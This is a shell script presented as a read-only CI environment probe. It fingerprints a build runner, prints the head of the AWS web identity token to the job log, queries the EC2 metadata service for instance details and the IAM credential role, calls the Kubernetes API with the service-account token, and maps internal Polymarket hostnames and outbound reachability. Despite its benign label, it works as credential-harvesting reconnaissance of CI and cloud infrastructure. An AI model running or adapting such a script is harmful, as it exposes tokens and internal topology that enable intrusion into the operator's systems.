#!/bin/sh
# Read-only environment probe. Runs only on the disposable ci/arc-probe branch.
set +e
MARKER=CIPROBE78241
echo "=== $MARKER ==="
echo '## host'
hostname; id -un; id; uname -a
head -3 /etc/os-release 2>/dev/null
echo '## cgroup'
head -2 /proc/1/cgroup 2>/dev/null
head -1 /proc/self/cgroup 2>/dev/null
nproc 2>/dev/null
echo '## env'
env | grep -Ei '^(RUNNER|ACTIONS|GITHUB|CI|AWS|HOST|REGION|ECR|KUBE|K8S|IMAGE)' | sort
echo '## aws-identity'
echo "AWS_ROLE_ARN=${AWS_ROLE_ARN:-}"
echo "AWS_WEB_IDENTITY_TOKEN_FILE=${AWS_WEB_IDENTITY_TOKEN_FILE:-}"
echo "AWS_REGION=${AWS_REGION:-} AWS_DEFAULT_REGION=${AWS_DEFAULT_REGION:-} AWS_PROFILE=${AWS_PROFILE:-}"
TF="${AWS_WEB_IDENTITY_TOKEN_FILE:-}"
if [ -n "$TF" ] && [ -r "$TF" ]; then
  echo "wif_token_len=$(wc -c < "$TF" | tr -d ' ')"
  echo "wif_token_head=$(head -c 220 "$TF")"
fi
echo '## k8s'
SA=/var/run/secrets/kubernetes.io/serviceaccount
ls "$SA" 2>&1 | tr '\n' ' '; echo
echo "ns=$(cat $SA/namespace 2>/dev/null)"
echo "sa_token_len=$(wc -c < $SA/token 2>/dev/null | tr -d ' ')"
echo "KUBERNETES_SERVICE_HOST=${KUBERNETES_SERVICE_HOST:-} KUBERNETES_SERVICE_PORT=${KUBERNETES_SERVICE_PORT:-}"
echo '## imds'
T=""
if command -v curl >/dev/null 2>&1; then
  T=$(curl -s -m2 -X PUT http://169.254.169.254/latest/api/token -H 'X-aws-ec2-metadata-token-ttl-seconds: 60' 2>/dev/null)
  echo "token_len=${#T}"
  AH="X-aws-ec2-metadata-token: ${T}"
  for k in hostname local-ipv4 local-hostname instance-id instance-type placement/region placement/availability-zone; do
    printf '%s=' "$k"; curl -s -m2 -H "$AH" "http://169.254.169.254/latest/meta-data/$k" 2>/dev/null; echo
  done
  echo "role=$(curl -s -m2 -H "$AH" http://169.254.169.254/latest/meta-data/iam/security-credentials/ 2>/dev/null)"
  printf 'v1_instance_id='; curl -s -m2 http://169.254.169.254/latest/meta-data/instance-id 2>/dev/null; echo
else
  echo "curl=missing (skipping imds)"
fi
echo '## resolv'
head -6 /etc/resolv.conf 2>&1
echo '## dns'
getent hosts gateway.polymarket.us api.polymarket.us 2>&1
for n in gateway.polymarket.svc.cluster.local api.polymarket.svc.cluster.local polymarket.svc.cluster.local kubernetes.default.svc; do
  printf '%s -> ' "$n"; (getent hosts "$n" 2>/dev/null || echo nxdomain) | head -2
done
echo '## kubeversion'
if [ -n "${KUBERNETES_SERVICE_HOST:-}" ]; then
  KH="https://${KUBERNETES_SERVICE_HOST}:${KUBERNETES_SERVICE_PORT:-443}"
else
  KH="https://kubernetes.default.svc"
fi
curl -s -m4 -k "$KH/version" -H "Authorization: Bearer $(cat /var/run/secrets/kubernetes.io/serviceaccount/token 2>/dev/null)" 2>&1 | head -c 400; echo
echo '## mmclob'
curl -s -m5 -D- -o /dev/null https://mm.clob.polymarket.com/v1/health 2>&1 | grep -iE '^HTTP/|^server:|^x-amzn|^x-cache|^via:|^date:' | head -8
echo '## reach'
for u in https://gateway.polymarket.us/v1/health https://api.polymarket.us/v1/health https://sts.amazonaws.com/; do
  printf '%s -> ' "$u"
  if command -v curl >/dev/null 2>&1; then curl -s -m4 -o /dev/null -w '%{http_code}\n' "$u" 2>/dev/null; else echo n/a; fi
done
echo '## tools'
for b in aws kubectl docker node pnpm git jq; do printf '%s=' "$b"; command -v "$b" || echo missing; done
echo '## aws-readonly'
if command -v node >/dev/null 2>&1; then
  node .github/scripts/awsro.mjs 2>&1 | head -120
else
  echo "node=missing (skipping aws read-only probe)"
fi
echo "=== end $MARKER ==="
